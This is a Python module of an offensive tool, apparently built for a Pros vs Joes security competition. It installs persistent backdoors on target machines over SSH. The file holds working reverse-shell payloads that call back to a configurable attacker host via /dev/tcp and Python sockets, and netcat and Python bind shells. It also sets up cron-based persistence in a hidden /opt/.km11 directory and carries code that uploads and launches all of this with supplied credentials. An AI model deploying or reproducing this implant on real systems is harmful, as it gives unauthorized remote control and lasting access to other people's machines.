"""
beacon - implant dropper for post-exploitation persistence on opponent boxes.

Deploys a minimal reverse-shell or bind-shell callback via SSH. Uses paramiko
(install with the [ssh] extra).

PvJ-authorized offensive capability — for use against opponent infrastructure
only. Never deploy on our own machines.
"""
from __future__ import annotations

import textwrap

from ..cartridge import Cartridge, CartridgeError
from ..ssh import connect

REVERSE_SHELL = textwrap.dedent("""\
    #!/bin/sh
    while true; do
        /bin/sh -i >& /dev/tcp/{host}/{port} 0>&1 2>/dev/null || \\
        python3 -c 'import socket,subprocess,os;s=socket.socket();s.connect(("{host}",{port}));os.dup2(s.fileno(),0);os.dup2(s.fileno(),1);os.dup2(s.fileno(),2);subprocess.call(["/bin/sh","-i"])' 2>/dev/null
        sleep 30
    done
""")

BIND_SHELL = textwrap.dedent("""\
    #!/bin/sh
    while true; do
        nc -lvp {port} -e /bin/sh 2>/dev/null || \\
        python3 -c 'import socket,subprocess;s=socket.socket();s.setsockopt(socket.SOL_SOCKET,socket.SO_REUSEADDR,1);s.bind(("0.0.0.0",{port}));s.listen(1);c,_=s.accept();import os;os.dup2(c.fileno(),0);os.dup2(c.fileno(),1);os.dup2(c.fileno(),2);subprocess.call(["/bin/sh","-i"])' 2>/dev/null
        sleep 30
    done
""")

PERSISTENCE_CRON = '(crontab -l 2>/dev/null; echo "* * * * * /opt/.km11/beacon.sh") | crontab -'


class Beacon(Cartridge):
    NAME = "beacon"
    DESCRIPTION = "deploy persistence callbacks on opponent boxes (reverse/bind shell)"

    def run(self, target=None, user="root", password=None, key_file=None, **kwargs) -> dict:
        host = target or kwargs.get("host")
        if not host:
            raise CartridgeError("beacon needs target=<ip>")

        cfg = self.ctx.config
        beacon_type = kwargs.get("type", "reverse_shell")
        callback_host = kwargs.get("callback_host") or cfg.get("beacon", "callback_host")
        callback_port = kwargs.get("callback_port") or cfg.get("beacon", "callback_port", "4444")

        if beacon_type == "reverse_shell" and not callback_host:
            raise CartridgeError("beacon reverse_shell needs callback_host in config or kwargs")

        if beacon_type == "reverse_shell":
            script = REVERSE_SHELL.format(host=callback_host, port=callback_port)
        elif beacon_type == "bind_shell":
            script = BIND_SHELL.format(port=callback_port)
        else:
            raise CartridgeError(f"unknown beacon type: {beacon_type}")

        user, password, key_file = self.ctx.resolve_creds(host, user, password, key_file)
        self.ctx.log.info(f"beacon: deploying {beacon_type} on {host}")

        session = connect(host, user, password, key_file, log=self.ctx.log)
        try:
            session.run("mkdir -p /opt/.km11")
            sftp = session.open_sftp()
            with sftp.file("/opt/.km11/beacon.sh", "w") as f:
                f.write(script)
            sftp.close()
            session.run("chmod +x /opt/.km11/beacon.sh")
            session.run(PERSISTENCE_CRON)
            session.run("nohup /opt/.km11/beacon.sh >/dev/null 2>&1 &")
            self.ctx.log.info(f"beacon: {beacon_type} deployed on {host}")
            return {"host": host, "type": beacon_type, "deployed": True}
        finally:
            session.close()
